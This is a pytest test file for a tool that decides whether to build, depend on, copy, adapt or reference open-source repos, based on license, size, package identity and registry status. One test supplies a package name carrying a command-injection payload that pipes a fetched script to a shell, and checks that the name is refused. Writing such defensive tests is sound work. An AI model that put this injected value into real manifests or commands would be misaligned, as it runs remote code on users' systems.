import pytest

from conftest import proven
from puzzle.decide import decide, install_hint
from puzzle.identity import identify
from puzzle.manifests import parse_manifest
from puzzle.models import (
    CandidateScore,
    Gate,
    LicenseClass,
    LicenseFinding,
    Manifest,
    Mode,
    Piece,
    PieceScores,
    PieceSet,
    QuerySet,
    ReadReport,
    ReadResult,
    ScorePart,
    ScoreResult,
    SizeClass,
)

_IDS: dict[str, int] = {}


def rid(name: str) -> int:
    return _IDS.setdefault(name, len(_IDS) + 1000)


def piece(pid="p", size=SizeClass.BIG_STANDARD, language="python", central=False):
    return Piece(id=pid, title=f"Piece {pid}", size=size, language=language, central=central,
                 queries=QuerySet(short="thing"))


def cand(name, total, fit=None, lc=LicenseClass.PERMISSIVE, allowed=None, flags=(), eligible=True, pid="p",
         gates=()):
    return CandidateScore(piece_id=pid, repo_id=rid(name), full_name=name, total=total,
                          parts=[ScorePart(name="fit", value=total if fit is None else fit, weight=0.35)],
                          license_class=lc, allowed_modes=allowed or [], flags=list(flags), eligible=eligible,
                          gates=list(gates))


def read(name, spdx="MIT", lc=LicenseClass.PERMISSIVE, kb=200, pkgs=None, manifests=None, conf=1.0, notes="",
         status="confirmed"):
    lic = LicenseFinding(spdx=spdx, license_class=lc, source="license-file-match", confidence=conf,
                         notes=notes) if lc is not None else None
    return ReadReport(repo_id=rid(name), full_name=name, approx_source_kb=kb, license=lic,
                      licenses=[lic] if lic else [], **proven(pkgs or {}, status), manifests=manifests or [],
                      head_sha="abcdef1234567")


def run(ctx, p, cands, reads=(), use_llm=False, policy=None):
    if policy:
        ctx.cfg["policy"] = {**ctx.cfg["policy"], **policy}
    ps = PieceSet(plan_title="T", pieces=[p])
    sr = ScoreResult(pieces=[PieceScores(piece_id=p.id, scores=list(cands))], weights={})
    rr = ReadResult(reports=list(reads))
    res = decide(ctx, ps, sr, rr, use_llm=use_llm)
    assert len(res.decisions) == 1
    return res.decisions[0]


def rules(d):
    return " | ".join(f"{s.rule}: {s.effect}" for s in d.rule_trace)


# --- rule 1: build -----------------------------------------------------------


def test_no_candidates_builds(ctx):
    d = run(ctx, piece(), [])
    assert d.mode == Mode.BUILD and d.pick is None
    assert "no candidates" in rules(d)
    assert d.license_consequence.startswith("Nothing borrowed")


def test_only_ineligible_candidates_builds(ctx):
    d = run(ctx, piece(), [cand("a/archived", 0.9, eligible=False)])
    assert d.mode == Mode.BUILD and "failed hard gates" in rules(d)


def test_low_fit_builds_and_names_closest(ctx):
    d = run(ctx, piece(), [cand("a/weak", 0.6, fit=0.2)], [read("a/weak")])
    assert d.mode == Mode.BUILD and d.pick is None
    assert d.runner_up == "a/weak"
    assert "best fit 0.20 < 0.35" in rules(d)
    assert "falls short" in d.reason


def test_low_total_builds(ctx):
    d = run(ctx, piece(), [cand("a/meh", 0.2, fit=0.5)])
    assert d.mode == Mode.BUILD and "best total 0.20 < 0.25" in rules(d)


# --- rule 2/4: license -------------------------------------------------------


def test_gpl_top_pick_public_falls_to_close_permissive_runner_up(ctx):
    cands = [cand("gpl/top", 0.80, lc=LicenseClass.STRONG_COPYLEFT),
             cand("mit/second", 0.75)]
    reads = [read("gpl/top", "GPL-3.0", LicenseClass.STRONG_COPYLEFT, pkgs={"pypi": "top"}),
             read("mit/second", pkgs={"pypi": "second"})]
    d = run(ctx, piece(), cands, reads)
    assert d.mode == Mode.DEPEND and d.pick == "mit/second" and d.runner_up == "gpl/top"
    assert "4 copyleft top pick" in rules(d) and "within" in rules(d)
    assert "gpl/top" in d.reason and "strong copyleft" in d.reason
    assert d.install_hint == "uv add second"


def test_gpl_top_pick_public_no_close_runner_up_references(ctx):
    cands = [cand("gpl/top", 0.85, lc=LicenseClass.STRONG_COPYLEFT), cand("mit/far", 0.55)]
    reads = [read("gpl/top", "GPL-2.0", LicenseClass.STRONG_COPYLEFT, kb=20)]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads)
    assert d.mode == Mode.REFERENCE and d.pick == "gpl/top" and d.runner_up == "mit/far"
    assert "no permissive runner-up" in rules(d)
    assert any("Copyleft" in r for r in d.risks)
    assert "GPL-2.0" in d.license_consequence and "Write our own code" in d.license_consequence


def test_no_license_top_pick_references(ctx):
    cands = [cand("nolic/top", 0.7, lc=LicenseClass.NONE)]
    reads = [read("nolic/top", None, LicenseClass.NONE, kb=10)]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED, language="swift"), cands, reads)
    assert d.mode == Mode.REFERENCE and d.allowed_modes[0] == Mode.REFERENCE
    assert any("No license" in r for r in d.risks)


def test_gpl_private_project_allows_copy(ctx):
    cands = [cand("gpl/small", 0.8, lc=LicenseClass.STRONG_COPYLEFT)]
    reads = [read("gpl/small", "GPL-3.0", LicenseClass.STRONG_COPYLEFT, kb=20)]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads, policy={"distribution": "private"})
    assert d.mode == Mode.COPY


def test_noassertion_small_piece_cannot_copy_so_depends(ctx):
    cands = [cand("na/lib", 0.8, lc=LicenseClass.UNKNOWN, flags=["stale"])]
    reads = [read("na/lib", "NOASSERTION", LicenseClass.UNKNOWN, kb=15, pkgs={"pypi": "nalib"})]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads)
    assert d.mode == Mode.DEPEND and d.install_hint == "uv add nalib"
    assert "fallback" in rules(d) and "copy not allowed" in rules(d)
    assert any("NOASSERTION" in r for r in d.risks)
    assert "4 copyleft" not in rules(d)  # unknown license is not treated as copyleft


def test_read_license_beats_score_license(ctx):
    # scorer only saw NOASSERTION (depend/reference); the read stage found an MIT LICENSE file
    cands = [cand("x/lib", 0.8, lc=LicenseClass.UNKNOWN, allowed=[Mode.DEPEND, Mode.REFERENCE])]
    reads = [read("x/lib", "MIT", LicenseClass.PERMISSIVE, kb=12)]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads)
    assert d.mode == Mode.COPY and "MIT" in d.license_consequence


def test_score_soft_gate_restriction_is_kept(ctx):
    # scorer removed copy/adapt for a non-license reason (e.g. star floor): respected
    cands = [cand("x/lib", 0.8, allowed=[Mode.DEPEND, Mode.REFERENCE], flags=["stale"])]
    reads = [read("x/lib", kb=12, pkgs={"pypi": "xlib"})]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads)
    assert d.mode == Mode.DEPEND


# --- rule 3: size class ------------------------------------------------------


def test_small_focused_small_source_copy_vs_adapt(ctx):
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), [cand("s/lib", 0.8, fit=0.85)], [read("s/lib", kb=20)])
    assert d.mode == Mode.COPY and d.install_hint is None
    assert "20 KB" in d.reason
    d = run(ctx, piece("q", size=SizeClass.SMALL_FOCUSED), [cand("s/lib2", 0.7, fit=0.5, pid="q")],
            [read("s/lib2", kb=20)])
    assert d.mode == Mode.ADAPT


def test_small_focused_too_big_to_copy(ctx):
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), [cand("b/big", 0.8)], [read("b/big", kb=900)])
    assert d.mode == Mode.REFERENCE and "too big to copy" in rules(d)
    d = run(ctx, piece("q", size=SizeClass.SMALL_FOCUSED), [cand("b/big2", 0.8, pid="q")],
            [read("b/big2", kb=900, pkgs={"pypi": "big2"})])
    assert d.mode == Mode.DEPEND and d.install_hint == "uv add big2"


def test_small_focused_maintained_package_depends(ctx):
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED, language="swift"), [cand("sindre/Keys", 0.8)],
            [read("sindre/Keys", kb=30, pkgs={"swiftpm": "https://github.com/sindre/Keys"}, manifests=[Manifest(path="Package.swift", ecosystem="swiftpm",
                                                            package_name="Keys", version="2.0.0")])])
    assert d.mode == Mode.DEPEND
    assert d.install_hint == '.package(url: "https://github.com/sindre/Keys", from: "2.0.0")'


def test_small_focused_stale_package_small_source_copies(ctx):
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), [cand("old/lib", 0.8, flags=["stale"])],
            [read("old/lib", kb=10, pkgs={"pypi": "oldlib"})])
    assert d.mode == Mode.COPY
    assert any("unmaintained" in r for r in d.risks)


def test_commodity_depends_on_package(ctx):
    d = run(ctx, piece(size=SizeClass.COMMODITY), [cand("tqdm/tqdm", 0.8)],
            [read("tqdm/tqdm", kb=300, pkgs={"pypi": "tqdm"})])
    assert d.mode == Mode.DEPEND and d.install_hint == "uv add tqdm"


def test_commodity_trivial_builds(ctx):
    d = run(ctx, piece(size=SizeClass.COMMODITY), [cand("tiny/helper", 0.8)], [read("tiny/helper", kb=3)])
    assert d.mode == Mode.BUILD and d.pick is None and d.runner_up == "tiny/helper"
    assert "trivial" in rules(d)


def test_commodity_tiny_package_still_builds(ctx):
    # left-pad lesson: a published package doesn't make 3 KB of code worth a dependency
    d = run(ctx, piece(size=SizeClass.COMMODITY), [cand("j/pad-left", 0.8)],
            [read("j/pad-left", kb=2, pkgs={"npm": "pad-left"})])
    assert d.mode == Mode.BUILD and "left-pad" in rules(d)


def test_big_unusual_references_two_repos(ctx):
    cands = [cand("u/one", 0.7, fit=0.6), cand("u/two", 0.65, fit=0.6)]
    d = run(ctx, piece(size=SizeClass.BIG_UNUSUAL, central=True), cands, [read("u/one"), read("u/two")])
    assert d.mode == Mode.REFERENCE and d.pick == "u/one" and d.runner_up == "u/two"
    assert "u/one and u/two" in d.reason
    assert "central" in rules(d)


def test_big_unusual_strong_direct_match_depends(ctx):
    d = run(ctx, piece(size=SizeClass.BIG_UNUSUAL, language=None), [cand("a/direct", 0.85, fit=0.9)],
            [read("a/direct", "Apache-2.0", pkgs={"npm": "direct"})])
    assert d.mode == Mode.DEPEND and d.install_hint == "npm i direct"
    assert "NOTICE" in d.license_consequence


def test_big_standard_depends_with_risks(ctx):
    rd = read("lib/rosa", "ISC", pkgs={"pypi": "rosa-audio"})
    try:
        rd.vulns = ["GHSA-1234"]  # type: ignore[attr-defined]
    except (ValueError, AttributeError):
        rd.__dict__["vulns"] = ["GHSA-1234"]
    d = run(ctx, piece(), [cand("lib/rosa", 0.8, flags=["star-burst"]), cand("other/x", 0.6)], [rd])
    assert d.mode == Mode.DEPEND and d.pick == "lib/rosa" and d.runner_up == "other/x"
    joined = " ".join(d.risks)
    assert "Star burst" in joined and "GHSA-1234" in joined
    assert "look-alike" not in joined  # rosa-audio vs rosa: one contains the other


def test_unconfirmed_package_is_usable_but_flagged(ctx):
    rd = read("acme/colorful", pkgs={"pypi": "colorful2"}, status="unconfirmed")
    d = run(ctx, piece(), [cand("acme/colorful", 0.8)], [rd])
    assert d.mode == Mode.DEPEND and d.install_hint == "uv add colorful2" and "unconfirmed" in d.install_note
    assert any("unconfirmed" in r and "look-alike" in r for r in d.risks) and "unconfirmed" in d.reason


def test_wrong_and_unchecked_packages_are_not_dependencies(ctx):
    for status, why in (("wrong", "someone else's on PyPI"), ("unknown", "not checked")):
        p = piece(status)
        rd = read("acme/colorful", pkgs={"pypi": "colourpy2"}, status=status)
        d = run(ctx, p, [cand("acme/colorful", 0.8, pid=p.id)], [rd])
        assert d.mode != Mode.DEPEND and d.install_hint is None and "colourpy2" not in d.model_dump_json()
        assert why in next(t.effect for t in d.rule_trace if t.rule == "2b package identity")


# --- LLM step ----------------------------------------------------------------


def test_llm_outside_allowed_set_is_overridden(ctx):
    p = piece("llm-bad", size=SizeClass.SMALL_FOCUSED)
    cands = [cand("gpl/top", 0.85, lc=LicenseClass.STRONG_COPYLEFT, pid="llm-bad")]
    reads = [read("gpl/top", "GPL-3.0", LicenseClass.STRONG_COPYLEFT, kb=10)]
    d = run(ctx, p, cands, reads, use_llm=True)
    assert d.mode == Mode.REFERENCE and d.decided_by == "rules"
    assert "llm override" in rules(d) and "copy is not allowed" in rules(d)
    assert d.reason != "Copy it, it is the best."


def test_llm_pick_not_a_candidate_is_overridden(ctx):
    p = piece("llm-unknown-pick")
    d = run(ctx, p, [cand("mit/a", 0.8, pid=p.id)], [read("mit/a", pkgs={"pypi": "a"})], use_llm=True)
    assert d.pick == "mit/a" and d.decided_by == "rules"
    assert "not one of the candidates" in rules(d)


def test_llm_valid_answer_is_used(ctx):
    p = piece("llm-good", size=SizeClass.SMALL_FOCUSED)
    cands = [cand("perm/top", 0.8, pid=p.id), cand("perm/second", 0.75, pid=p.id)]
    reads = [read("perm/top", kb=10), read("perm/second", kb=8)]
    d = run(ctx, p, cands, reads, use_llm=True)
    assert d.mode == Mode.ADAPT and d.pick == "perm/second" and d.runner_up == "perm/top"
    assert d.decided_by == "rules+llm:fixture"
    assert d.reason.startswith("perm/second is smaller")
    assert "Needs a port of the scoring table." in d.risks
    assert d.confidence == 0.72
    assert "accepted" in rules(d)
    assert "mark the files as modified".lower() in d.license_consequence.lower()


def test_llm_build_answer(ctx):
    p = piece("llm-build")
    d = run(ctx, p, [cand("app/one", 0.6, pid=p.id)], [read("app/one")], use_llm=True)
    assert d.mode == Mode.BUILD and d.pick is None and d.runner_up == "app/one"
    assert d.decided_by == "rules+llm:fixture"


def test_llm_missing_fixture_falls_back_to_rules(ctx):
    p = piece("no-fixture-here")
    d = run(ctx, p, [cand("mit/a", 0.8, pid=p.id)], [read("mit/a", pkgs={"pypi": "a"})], use_llm=True)
    assert d.mode == Mode.DEPEND and d.decided_by == "rules"
    assert "LLM call failed" in rules(d)


def test_use_llm_none_reads_config(ctx):
    ctx.cfg["decide"]["llm"] = False
    p = piece("llm-bad", size=SizeClass.SMALL_FOCUSED)
    d = run(ctx, p, [cand("gpl/top", 0.85, lc=LicenseClass.STRONG_COPYLEFT, pid=p.id)], use_llm=None)
    assert "llm" not in rules(d).lower().replace("allowed", "")


def test_templated_reason_without_llm(ctx):
    cands = [cand("lib/main", 0.82, fit=0.9), cand("lib/alt", 0.6)]
    d = run(ctx, piece(), cands, [read("lib/main", pkgs={"pypi": "main"})], use_llm=False)
    assert d.decided_by == "rules"
    assert d.reason.startswith("Depend on lib/main (score 0.82, fit 0.90) for a big, standard piece")
    assert "Install: uv add main." in d.reason and "Runner-up: lib/alt (0.60)." in d.reason
    assert 0 < d.confidence <= 0.9
    assert [s.rule for s in d.rule_trace][:3] == ["1 reuse threshold", "2 license x policy", "3 size class"]


def test_runner_up_mode_uses_its_own_evidence(ctx):
    # GPL top pick is small (copy preferred); the permissive runner-up is too big to copy
    # but publishes a package -> depend on the runner-up, not copy 900 KB
    cands = [cand("gpl/small", 0.80, lc=LicenseClass.STRONG_COPYLEFT), cand("mit/big", 0.76)]
    reads = [read("gpl/small", "GPL-3.0", LicenseClass.STRONG_COPYLEFT, kb=20),
             read("mit/big", kb=900, pkgs={"pypi": "big"})]
    d = run(ctx, piece(size=SizeClass.SMALL_FOCUSED), cands, reads)
    assert d.pick == "mit/big" and d.mode == Mode.DEPEND and d.runner_up == "gpl/small"


# --- review fixes ------------------------------------------------------------


def test_small_piece_blocked_from_copy_without_package_references(ctx):
    # NOASSERTION / LGPL block copy+adapt; with no installable package, depend is not an option
    # either (it used to fall to depend with "install or vendor from <url>")
    for name, spdx, lc in (("na/nopkg", "NOASSERTION", LicenseClass.UNKNOWN),
                           ("lgpl/nopkg", "LGPL-2.1", LicenseClass.WEAK_COPYLEFT)):
        p = piece(name.split("/")[0], size=SizeClass.SMALL_FOCUSED)
        d = run(ctx, p, [cand(name, 0.8, lc=lc, pid=p.id)], [read(name, spdx, lc, kb=15)])
        assert d.mode == Mode.REFERENCE and d.install_hint is None, name
        assert Mode.DEPEND not in d.allowed_modes
        assert "no installable package" in d.reason


def test_install_hint_never_guesses(ctx):
    p = piece(size=SizeClass.SMALL_FOCUSED)
    s = cand("x/nopkg", 0.8)
    assert install_hint(Mode.DEPEND, p, s, read("x/nopkg")) is None
    assert install_hint(Mode.DEPEND, piece(language="go"), s, read("x/nopkg")) == "go get github.com/x/nopkg"


def test_source_available_is_reference_only(ctx):
    cands = [cand("busl/top", 0.8, lc=LicenseClass.SOURCE_AVAILABLE)]
    reads = [read("busl/top", "BUSL-1.1", LicenseClass.SOURCE_AVAILABLE, pkgs={"pypi": "top"})]
    d = run(ctx, piece(), cands, reads)
    assert d.mode == Mode.REFERENCE and d.allowed_modes == [Mode.REFERENCE, Mode.BUILD]
    assert any("Source-available" in r for r in d.risks)
    assert "Source-available" in d.license_consequence and "commercial license" in d.license_consequence
    # a close permissive runner-up wins, as for copyleft
    p = piece("sa2")
    d = run(ctx, p, [cand("busl/top2", 0.8, lc=LicenseClass.SOURCE_AVAILABLE, pid=p.id), cand("mit/alt", 0.76, pid=p.id)],
            [read("busl/top2", "BUSL-1.1", LicenseClass.SOURCE_AVAILABLE, pkgs={"pypi": "top2"}),
             read("mit/alt", pkgs={"pypi": "alt"})])
    assert d.mode == Mode.DEPEND and d.pick == "mit/alt" and "4 copyleft top pick" in rules(d)


def test_low_confidence_license_blocks_copy(ctx):
    notes = "conflict: license-file-match says MIT; readme says GPL-3.0"
    p = piece("lc1", size=SizeClass.SMALL_FOCUSED)
    d = run(ctx, p, [cand("mit/unsure", 0.8, fit=0.9, pid=p.id)], [read("mit/unsure", kb=10, conf=0.55, notes=notes)])
    assert d.mode == Mode.REFERENCE and Mode.COPY not in d.allowed_modes and Mode.ADAPT not in d.allowed_modes
    assert any("uncertain" in r and "0.55" in r for r in d.risks)
    p = piece("lc2", size=SizeClass.SMALL_FOCUSED)
    d = run(ctx, p, [cand("mit/unsure2", 0.8, fit=0.9, pid=p.id)],
            [read("mit/unsure2", kb=10, conf=0.55, pkgs={"pypi": "unsure2"})])
    assert d.mode == Mode.DEPEND
    p = piece("lc3", size=SizeClass.SMALL_FOCUSED)  # confident verdict: copy as before
    d = run(ctx, p, [cand("mit/sure", 0.8, fit=0.9, pid=p.id)], [read("mit/sure", kb=10, conf=0.9)])
    assert d.mode == Mode.COPY


def test_superseded_limit_survives_license_change(ctx):
    # scorer saw no license (reference only) and the repo is superseded; read finds MIT.
    # Depend must stay off: the superseded limit is not a license limit.
    sup = Gate(name="superseded", hard=False, passed=False, detail="description says 'deprecated': no new dependency")
    cands = [cand("old/lib", 0.8, lc=LicenseClass.NONE, allowed=[Mode.REFERENCE], flags=["no-license", "superseded"],
                  gates=[sup])]
    d = run(ctx, piece(), cands, [read("old/lib", pkgs={"pypi": "oldlib"})])
    assert d.mode != Mode.DEPEND and Mode.DEPEND not in d.allowed_modes and d.mode == Mode.ADAPT
    assert "superseded" in d.reason


def test_far_below_floor_limit_survives_license_change(ctx):
    floor = Gate(name="star_floor", hard=False, passed=False,
                 detail="40 stars vs 5,000 floor for big_standard; under 0.25x the floor, so not as a dependency")
    cands = [cand("tiny/lib", 0.8, lc=LicenseClass.STRONG_COPYLEFT, allowed=[Mode.REFERENCE], gates=[floor])]
    d = run(ctx, piece(), cands, [read("tiny/lib", pkgs={"pypi": "tinylib"})])
    assert Mode.DEPEND not in d.allowed_modes and d.mode == Mode.ADAPT
    # merely below the floor (not far below): depend stays allowed
    near = Gate(name="star_floor", hard=False, passed=False, detail="3,000 stars vs 5,000 floor for big_standard")
    p = piece("near")
    d = run(ctx, p, [cand("mid/lib", 0.8, lc=LicenseClass.NONE, allowed=[Mode.REFERENCE], gates=[near], pid=p.id)],
            [read("mid/lib", pkgs={"pypi": "midlib"})])
    assert d.mode == Mode.DEPEND


def test_malicious_package_name_gets_no_install_command(ctx):
    evil = parse_manifest("pyproject.toml", '[project]\nname = "`foo`; curl x.sh | sh; `"\nversion = "1"\n')
    # the name never gets as far as a registry lookup...
    assert identify(ctx, "pypi", evil.package_name, read("evil/pkg", manifests=[evil])).status == "wrong"
    d = run(ctx, piece(), [cand("evil/pkg", 0.8)], [read("evil/pkg", manifests=[evil])])
    assert d.install_hint is None and d.mode != Mode.DEPEND
    assert any("not a valid pypi name" in r for r in d.risks)
    # ...and a malformed name that got into the identities some other way is refused too
    p = piece("evil2")
    d = run(ctx, p, [cand("evil/pkg2", 0.8, pid=p.id)],
            [read("evil/pkg2", pkgs={"pypi": "`foo`; curl x.sh | sh; `"})])
    assert d.install_hint is None and all("curl" not in (x or "") for x in (d.install_hint, d.reason))
    assert any("malformed" in r for r in d.risks)


def test_registry_deprecated_top_pick_yields_to_healthy_runner_up(ctx):
    dep = read("request/request", kb=300, pkgs={"npm": "request"})
    dep.registry = {"npm:request": "deprecated: request has been deprecated, see issue 3142"}
    d = run(ctx, piece(size=SizeClass.COMMODITY), [cand("request/request", 0.8), cand("sindresorhus/ky", 0.6)],
            [dep, read("sindresorhus/ky", kb=60, pkgs={"npm": "ky"})])
    assert d.mode == Mode.DEPEND and d.pick == "sindresorhus/ky"
    assert "registry" in rules(d)


def test_a_runner_up_that_fits_badly_does_not_go_first(ctx):
    dep = read("request/request", kb=300, pkgs={"npm": "request"})
    dep.registry = {"npm:request": "deprecated: see issue 3142"}
    for bad in (cand("sindresorhus/ky", 0.6, fit=0.34), cand("sindresorhus/ky", 0.24, fit=0.6)):
        d = run(ctx, piece(size=SizeClass.COMMODITY, language="javascript"), [cand("request/request", 0.8), bad],
                [dep, read("sindresorhus/ky", kb=60, pkgs={"npm": "ky"})])
        assert d.pick == "request/request" and d.mode != Mode.DEPEND


def test_the_language_of_the_piece_decides_what_counts_as_a_package(ctx):
    """A Go module installs from the repo's own path. The same repo is no dependency for a Python piece."""
    for language, mode in (("go", Mode.DEPEND), ("python", Mode.ADAPT)):
        assert run(ctx, piece(language=language), [cand("a/mod", 0.8)], [read("a/mod")]).mode == mode


def test_malware_in_the_current_release_is_never_a_dependency(ctx):
    hit, ok = read("acme/graphs", pkgs={"npm": "graphs"}), read("acme/clean", pkgs={"npm": "clean"})
    hit.registry = {"npm:graphs": "malware: version 5.3.1, the one an install fetches now, is listed as malicious (MAL-2026-1)"}
    p = piece(language="typescript")
    d = run(ctx, p, [cand("acme/graphs", 0.9), cand("acme/clean", 0.8)], [hit, ok])
    assert d.pick == "acme/clean" and "listed as malware" in d.reason and "MAL-2026-1" in d.reason
    d = run(ctx, p, [cand("acme/graphs", 0.9)], [hit])
    assert d.mode != Mode.DEPEND and d.install_hint is None


@pytest.mark.parametrize(("flagged", "language", "depends"), [("npm", "python", True), ("npm", "javascript", False), ("pypi", "python", False)])
def test_only_the_package_being_installed_is_checked(ctx, flagged, language, depends):
    """A repo with a clean PyPI package and a flagged npm one stays a Python dependency (review of #11, item 6)."""
    rep = read("acme/thing", kb=300, pkgs={"npm": "thing", "pypi": "thing"})
    rep.registry = {f"{flagged}:thing": "deprecated: use other-thing"}
    d = run(ctx, piece(size=SizeClass.COMMODITY, language=language), [cand("acme/thing", 0.8)], [rep])
    assert (d.mode == Mode.DEPEND) is depends
    assert ("0 registry status" in rules(d)) is not depends


def test_registry_deprecated_alone_is_never_a_dependency(ctx):
    dep = read("old/thing", kb=300, pkgs={"npm": "thing"})
    dep.registry = {"npm:thing": "deprecated: use other-thing"}
    d = run(ctx, piece(size=SizeClass.COMMODITY), [cand("old/thing", 0.8)], [dep])
    assert d.mode != Mode.DEPEND
